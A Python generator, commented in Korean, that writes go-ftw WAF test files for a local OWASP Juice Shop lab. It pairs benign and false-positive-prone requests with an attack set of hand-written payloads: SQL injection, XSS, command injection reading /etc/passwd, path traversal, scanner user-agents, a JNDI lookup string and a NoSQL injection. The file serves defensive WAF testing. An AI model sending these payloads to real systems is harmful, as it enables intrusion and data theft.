"""정상·위험 요청 세트 v0 생성기.

go-ftw(v2.8.0, ftw-tests-schema v3) 형식의 시험 파일과 manifest를 waf/requests/generated/에 쓴다.
같은 시드와 같은 생성기면 바이트 단위로 같은 결과가 나와야 한다(just reqset-check가 검사한다).

저장소 루트에서 실행:
  uv run --project services/agent python waf/requests/generate.py
"""

import base64
import hashlib
import json
import random
from collections import Counter
from dataclasses import dataclass, field
from pathlib import Path
from urllib.parse import quote

VERSION = "v0"
SEED = 2026
HERE = Path(__file__).resolve().parent
OUT = HERE / "generated"

TEST_ID_HEADER = "X-DefenseLoop-Test-Id"
JUICE_SHOP_IMAGE = (
    "bkimminich/juice-shop:v20.5.0@sha256:c9fee339f833aafdcd7da115c9b99409f2766de5e2882f0267838efafbfedd09"
)
# 시험 파일의 기본 목적지. 실제 목적지는 go-ftw 설정(testoverride)으로 바꾼다.
DEST_ADDR = "127.0.0.1"
DEST_PORT = 18080

BASE_HEADERS = {
    "Host": "juice-shop.lab",
    "User-Agent": (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
        "Chrome/131.0.0.0 Safari/537.36"
    ),
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "ko-KR,ko;q=0.9,en-US;q=0.8,en;q=0.7",
}
PAGE_ACCEPT = "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"

# Juice Shop v20.5.0 데이터(GET /api/Products로 확인). 앱 버전이 바뀌면 다시 확인한다.
PRODUCT_IDS = [1, 2, 3, 4, 5, 6, 7, 8, 9, 13, 14, 15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26]
PRODUCT_IMAGES = ["apple_juice.jpg", "orange_juice.jpg", "eggfruit_juice.jpg", "raspberry_juice.jpg", "lemon_juice.jpg"]

# --- 정상 값(업무 흐름) ---
SEARCH_TERMS = [
    "apple",
    "orange",
    "eggfruit",
    "raspberry",
    "lemon",
    "banana",
    "t-shirt",
    "sticker",
    "magnets",
    "mug",
    "hoodie",
    "smoothie",
    "quince",
    "carrot",
    "strawberry",
    "melon",
    "grape",
    "pineapple",
    "juice",
    "owasp",
    "사과",
    "오렌지 주스",
    "바나나",
    "스티커",
    "",
]
REVIEW_TEXTS = [
    "정말 맛있어요. 또 살게요.",
    "배송이 빨랐어요",
    "Great taste, would buy again.",
    "Too sweet for me.",
    "가격 대비 괜찮아요",
    "Perfect for breakfast",
    "아이들이 좋아해요",
    "Nice packaging",
    "조금 셔요",
    "Fresh and cold",
]
NAMES = ["kim.minsu", "lee.jiyoung", "park.seojun", "choi.yuna", "jung.hoon", "alex.smith", "maria.garcia", "sato.yuki"]
DOMAINS = ["example.com", "example.org", "example.net"]
PASSWORDS = ["Summer2026", "juice-lover-77", "qwerty1234", "MyCat2019", "blue.sky.88", "Pa55word"]
APP_SHELL_GETS = [
    "/rest/languages",
    "/rest/admin/application-version",
    "/rest/admin/application-configuration",
    "/rest/captcha",
    "/api/SecurityQuestions",
    "/rest/user/whoami",
    "/api/Quantitys",
    "/api/Deliverys",
    "/rest/memories",
    "/rest/tags",
    "/api/Recycles",
    "/api/Feedbacks",
    "/api/Challenges/?name=Score%20Board",
    "/ftp",
    "/ftp/legal.md",
]

# --- 오탐 유발형 정상 값(hard negative) ---
# 공격 문법의 일부(예약어, 따옴표, 기호, 경로, 명령어 이름)가 들어 있지만 사람이 실제로 입력할 만한 값이다.
# 들어가는 자리의 쿼리·마크업·명령 구조를 바꾸려는 구문(따옴표를 닫고 조건을 붙이는 것, 태그·이벤트 속성,
# 명령 구분자 뒤의 명령)은 넣지 않는다. 그런 값은 attack 세트에 둔다.
HARD_NEGATIVES = {
    "sql-words": [
        "select the best juice",
        "union of apple and banana",
        "drop shipping available?",
        "order by price please",
        "where is my order",
        "insert coin to continue",
        "delete my old review",
        "update: still tastes great",
        "1 or 2 bottles",
        "table for two",
        "join the juice club",
        "having fun with lemons",
    ],
    "quotes": [
        "O'Reilly",
        "it's great",
        "don't like it",
        "Rock 'n' Roll juice",
        '"best" juice ever',
        "Ma'am, this is a juice shop",
    ],
    "symbols": [
        "50% off; today only",
        "Tom & Jerry",
        "C++ / C# books",
        "price >= 10 and < 20",
        "1=1 deal",
        "--- great ---",
        "#1 seller",
        "$5 juice",
        "(lemon) [orange] {apple}",
        "x*y=z",
        "100% juice!!!",
        "key=value",
    ],
    "path-like": [
        "wait... what?",
        "C:\\Users\\kim\\Desktop",
        "folder/sub/file.txt",
        "/home is where the juice is",
        "I saw /etc/passwd in a movie",
    ],
    "code-talk": [
        "rm -rf is scary",
        "I love javascript and juice",
        "onerror handling is hard",
        "alert: new flavor!",
        "the script for the ad was funny",
        "eval of the taste: 5/5",
    ],
    "unicode": [
        "사과주스 최고 🍎",
        "오렌지🍊 + 레몬🍋",
        "りんごジュース",
        "Ünïcödé façade",
        "Ελληνικά",
        "😀😀😀",
        "\uff1c전각\uff1e 기호도 써요",  # 전각 부등호(U+FF1C, U+FF1E). 일부러 넣은 값이다.
    ],
}
HARD_NEGATIVE_EMAILS = ["kim.minsu+shop@example.com", "o'brien@example.com", "first.last@sub.example.co.kr"]
HARD_NEGATIVE_PASSWORDS = ["P@ss'w0rd--", "Tr0ub4dor&3", "correct horse battery staple", "<3MyJuice", "a1b2c3!@#$%^"]

# --- 위험 값(승인된 시험 페이로드, 직접 작성) ---
SQLI = [
    "' OR 1=1--",
    "' OR '1'='1",
    "admin@juice-sh.op'--",
    "')) UNION SELECT id,email,password,role,deluxeToken,lastLoginIp,profileImage,totpSecret,isActive FROM Users--",
    "1' AND 1=(SELECT COUNT(*) FROM sqlite_master)--",
    "'; DROP TABLE Users;--",
    "' UNION SELECT sql FROM sqlite_master--",
]
XSS = [
    "<script>alert(1)</script>",
    '<iframe src="javascript:alert(`xss`)">',
    "<img src=x onerror=alert(1)>",
    "<svg/onload=alert(document.cookie)>",
    '"><script>alert(1)</script>',
    "javascript:alert(1)",
]
CMDI = ["; cat /etc/passwd", "| id", "`id`", "$(whoami)", "&& ping -c 1 127.0.0.1"]
TRAVERSAL_URIS = [
    "/ftp/..%2f..%2f..%2f..%2fetc%2fpasswd",
    "/ftp/legal.md%2500.pdf",
    "/ftp/package.json.bak%2500.md",
    "/assets/..%2f..%2f..%2fetc%2fpasswd",
    "/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "/rest/products/search?q=..%2f..%2f..%2f..%2fetc%2fpasswd",
]
SCANNER_AGENTS = [
    "sqlmap/1.8.2#stable (https://sqlmap.org)",
    "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000003)",
    "Nmap Scripting Engine; https://nmap.org/book/nse.html",
]
JNDI = "${jndi:ldap://attacker.invalid/a}"  # .invalid는 해석되지 않는 예약 도메인이다.


@dataclass
class Req:
    desc: str
    category: str
    point: str  # 요청을 넣은 자리. 예: "GET /rest/products/search q"
    method: str
    uri: str
    status: int  # 기대 상태 코드: WAF 없이 앱이 돌려주는 코드, 위험 요청은 차단(403)
    body: dict[str, object] | None = None
    headers: dict[str, str] = field(default_factory=dict)


def search(value: str, status: int, category: str, desc: str) -> Req:
    return Req(
        desc, category, "GET /rest/products/search q", "GET", f"/rest/products/search?q={quote(value, safe='')}", status
    )


def review(product_id: int, message: str, status: int, category: str, desc: str) -> Req:
    body: dict[str, object] = {"message": message, "author": "anonymous"}
    return Req(
        desc,
        category,
        "PUT /rest/products/{id}/reviews message",
        "PUT",
        f"/rest/products/{product_id}/reviews",
        status,
        body,
    )


def login(email: str, password: str, status: int, category: str, point: str, desc: str) -> Req:
    return Req(desc, category, point, "POST", "/rest/user/login", status, {"email": email, "password": password})


def search_status(value: str) -> int:
    # 검색은 입력을 SQL 문자열에 그대로 이어 붙인다(Juice Shop의 의도된 취약점). 작은따옴표가 있으면 앱이 500을 낸다.
    return 500 if "'" in value else 200


def login_status(email: str) -> int:
    # 로그인도 이메일을 SQL에 이어 붙인다. 비밀번호는 해시한 뒤 넣으므로 영향이 없다. 없는 계정이면 401이다.
    return 500 if "'" in email else 401


def benign_flow(rng: random.Random) -> list[Req]:
    reqs = [Req("메인 화면", "page", "GET /", "GET", "/", 200, headers={"Accept": PAGE_ACCEPT})]
    for path in APP_SHELL_GETS:
        reqs.append(Req(f"화면 초기 호출 {path}", "app-shell", f"GET {path.split('?')[0]}", "GET", path, 200))
    for term in SEARCH_TERMS:
        reqs.append(search(term, 200, "search", f"상품 검색: {term or '(빈 검색어)'}"))
    for pid in rng.sample(PRODUCT_IDS, 10):
        reqs.append(Req(f"상품 상세 {pid}", "product", "GET /api/Products/{id}", "GET", f"/api/Products/{pid}", 200))
    for pid in rng.sample(PRODUCT_IDS, 6):
        uri = f"/rest/products/{pid}/reviews"
        reqs.append(Req(f"상품 리뷰 목록 {pid}", "product", "GET /rest/products/{id}/reviews", "GET", uri, 200))
    for image in PRODUCT_IMAGES:
        uri = f"/assets/public/images/products/{image}"
        reqs.append(Req(f"상품 이미지 {image}", "asset", "GET /assets/public/images/products/{file}", "GET", uri, 200))
    for text in REVIEW_TEXTS:
        reqs.append(review(rng.choice(PRODUCT_IDS), text, 201, "review", f"리뷰 작성: {text}"))
    for _ in range(8):
        email = f"{rng.choice(NAMES)}@{rng.choice(DOMAINS)}"
        point = "POST /rest/user/login body"
        reqs.append(login(email, rng.choice(PASSWORDS), 401, "login", point, f"로그인 실패(없는 계정): {email}"))
    for _ in range(3):
        email = f"{rng.choice(NAMES)}@{rng.choice(DOMAINS)}"
        uri = f"/rest/user/security-question?email={quote(email, safe='')}"
        reqs.append(
            Req(f"비밀번호 찾기 질문 조회: {email}", "account", "GET /rest/user/security-question", "GET", uri, 200)
        )
    for _ in range(3):
        order_id = f"{rng.randrange(16**4):04x}-{rng.randrange(16**16):016x}"
        uri = f"/rest/track-order/{order_id}"
        reqs.append(Req(f"주문 추적 {order_id}", "order", "GET /rest/track-order/{id}", "GET", uri, 200))
    for basket in (1, 2):
        uri = f"/rest/basket/{basket}"
        reqs.append(Req(f"로그인 만료 뒤 장바구니 조회 {basket}", "basket", "GET /rest/basket/{id}", "GET", uri, 401))
    return reqs


def hard_negative(rng: random.Random) -> list[Req]:
    reqs: list[Req] = []
    for category, values in HARD_NEGATIVES.items():
        for value in values:
            reqs.append(search(value, search_status(value), category, f"검색어에 {category}: {value}"))
            reqs.append(review(rng.choice(PRODUCT_IDS), value, 201, category, f"리뷰에 {category}: {value}"))
    long_text = " ".join(rng.choice(REVIEW_TEXTS) for _ in range(150))
    reqs.append(review(rng.choice(PRODUCT_IDS), long_text, 201, "long", f"긴 리뷰({len(long_text)}자)"))
    long_search = " ".join(rng.choice(SEARCH_TERMS[:20]) for _ in range(60))
    reqs.append(search(long_search, 200, "long", f"긴 검색어({len(long_search)}자)"))
    for email in HARD_NEGATIVE_EMAILS:
        password = rng.choice(PASSWORDS)
        reqs.append(
            login(
                email, password, login_status(email), "email", "POST /rest/user/login body", f"특수문자 이메일: {email}"
            )
        )
    for password in HARD_NEGATIVE_PASSWORDS:
        email = f"{rng.choice(NAMES)}@{rng.choice(DOMAINS)}"
        reqs.append(
            login(email, password, 401, "password", "POST /rest/user/login body", f"특수문자 비밀번호: {password}")
        )
    return reqs


def attack(rng: random.Random) -> list[Req]:
    reqs: list[Req] = []
    login_point = "POST /rest/user/login body"
    for payload in SQLI:
        reqs.append(search(payload, 403, "sqli", f"SQL 인젝션(검색): {payload}"))
        reqs.append(login(payload, rng.choice(PASSWORDS), 403, "sqli", login_point, f"SQL 인젝션(로그인): {payload}"))
    for payload in XSS:
        reqs.append(search(payload, 403, "xss", f"XSS(검색): {payload}"))
        reqs.append(review(rng.choice(PRODUCT_IDS), payload, 403, "xss", f"XSS(리뷰): {payload}"))
    for payload in CMDI:
        reqs.append(search(payload, 403, "cmdi", f"명령 주입(검색): {payload}"))
        reqs.append(review(rng.choice(PRODUCT_IDS), payload, 403, "cmdi", f"명령 주입(리뷰): {payload}"))
    for uri in TRAVERSAL_URIS:
        reqs.append(Req(f"경로 조작: {uri}", "traversal", "URI path", "GET", uri, 403))
    for agent in SCANNER_AGENTS:
        reqs.append(
            Req(f"스캐너 User-Agent: {agent}", "scanner", "User-Agent", "GET", "/", 403, headers={"User-Agent": agent})
        )
    reqs.append(search(JNDI, 403, "jndi", f"JNDI 조회 문자열(검색): {JNDI}"))
    reqs.append(
        Req(
            f"JNDI 조회 문자열(헤더): {JNDI}", "jndi", "X-Api-Version", "GET", "/", 403, headers={"X-Api-Version": JNDI}
        )
    )
    nosql: dict[str, object] = {"id": {"$ne": -1}, "message": "NoSQL Injection!"}
    reqs.append(
        Req(
            "NoSQL 연산자 주입(리뷰 수정)",
            "nosqli",
            "PATCH /rest/products/reviews body",
            "PATCH",
            "/rest/products/reviews",
            403,
            nosql,
        )
    )
    return reqs


def to_test(set_name: str, index: int, req: Req) -> dict[str, object]:
    headers = {**BASE_HEADERS, **req.headers, TEST_ID_HEADER: test_id(set_name, index)}
    stage_input: dict[str, object] = {
        "dest_addr": DEST_ADDR,
        "port": DEST_PORT,
        "protocol": "http",
        "method": req.method,
        "uri": req.uri,
        "headers": headers,
    }
    if req.body is not None:
        headers["Content-Type"] = "application/json"
        data = json.dumps(req.body, ensure_ascii=False, separators=(",", ":"))
        if "{{" in data:  # go-ftw는 data를 Go 템플릿으로 해석한다. 그대로 보내려면 base64로 넣는다.
            stage_input["encoded_data"] = base64.b64encode(data.encode()).decode()
        else:
            stage_input["data"] = data
    return {
        "test_id": index,
        "desc": req.desc,
        "tags": [set_name, req.category],
        "stages": [{"input": stage_input, "output": {"status": req.status}}],
    }


def scalar(value: object) -> str:
    if isinstance(value, bool):
        return "true" if value else "false"
    if isinstance(value, int):
        return str(value)
    if isinstance(value, str):
        return json.dumps(value, ensure_ascii=False)  # JSON 문자열은 YAML 큰따옴표 문자열로도 유효하다.
    raise TypeError(type(value))


def emit(value: object, indent: int = 0) -> list[str]:
    pad = " " * indent
    lines: list[str] = []
    if isinstance(value, dict):
        for key, item in value.items():
            if isinstance(item, dict | list):
                lines.append(f"{pad}{key}:")
                lines.extend(emit(item, indent + 2))
            else:
                lines.append(f"{pad}{key}: {scalar(item)}")
    elif isinstance(value, list):
        for item in value:
            if isinstance(item, dict | list):
                inner = emit(item, indent + 2)
                inner[0] = f"{pad}- {inner[0][indent + 2 :]}"
                lines.extend(inner)
            else:
                lines.append(f"{pad}- {scalar(item)}")
    return lines


def sha256(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def build_sets() -> list[tuple[str, str, int, str, list[Req]]]:
    """(세트 이름, 라벨, go-ftw rule_id, 설명, 요청 목록). 실험 스크립트도 이 함수로 요청의 메타데이터를 얻는다."""
    rng = random.Random(SEED)
    return [
        ("benign-flow", "benign", 100, "Juice Shop 화면 흐름의 정상 요청", benign_flow(rng)),
        ("hard-negative", "benign", 200, "공격 문법 일부가 섞인 정상 입력(오탐 유발형)", hard_negative(rng)),
        ("attack", "attack", 300, "승인된 시험 페이로드(직접 작성)", attack(rng)),
    ]


def test_id(set_name: str, index: int) -> str:
    return f"{set_name}-{index:04d}"


def main() -> None:
    sets = build_sets()
    OUT.mkdir(exist_ok=True)
    manifest_sets = []
    for name, label, rule_id, description, reqs in sets:
        doc = {
            "meta": {"author": "DefenseLoop", "description": description, "name": f"{name}.yaml", "tags": [label]},
            "rule_id": rule_id,
            "tests": [to_test(name, i, r) for i, r in enumerate(reqs, start=1)],
        }
        text = "---\n" + "\n".join(emit(doc)) + "\n"
        (OUT / f"{name}.yaml").write_text(text, encoding="utf-8", newline="\n")
        manifest_sets.append(
            {
                "name": name,
                "label": label,
                "rule_id": rule_id,
                "file": f"{name}.yaml",
                "count": len(reqs),
                "sha256": sha256(text.encode()),
                "by_category": dict(sorted(Counter(r.category for r in reqs).items())),
                "by_point": dict(sorted(Counter(r.point for r in reqs).items())),
                "by_method": dict(sorted(Counter(r.method for r in reqs).items())),
                "by_expected_status": {str(k): v for k, v in sorted(Counter(r.status for r in reqs).items())},
            }
        )
    manifest = {
        "version": VERSION,
        "seed": SEED,
        "generator": "waf/requests/generate.py",
        "generator_sha256": sha256(Path(__file__).read_bytes().replace(b"\r\n", b"\n")),  # 줄끝 차이를 없앤다
        "format": "go-ftw v2.8.0 (ftw-tests-schema v3), cloud mode",
        "target_app": JUICE_SHOP_IMAGE,
        "test_id_header": TEST_ID_HEADER,
        "label_rule": "세트로 정한다. benign-flow·hard-negative는 정상, attack은 위험. 기준은 waf/requests/README.md",
        "expected_status_rule": "정상 요청은 WAF 없이 앱이 돌려주는 상태 코드, 위험 요청은 403(차단)",
        "sources": [{"name": "DefenseLoop 직접 작성", "license": "저장소 라이선스를 따른다"}],
        "total": sum(len(reqs) for *_, reqs in sets),
        "sets": manifest_sets,
    }
    text = json.dumps(manifest, ensure_ascii=False, indent=2) + "\n"
    (OUT / "manifest.json").write_text(text, encoding="utf-8", newline="\n")
    print(f"{manifest['total']}건: " + ", ".join(f"{name} {len(reqs)}" for name, _, _, _, reqs in sets))


if __name__ == "__main__":
    main()
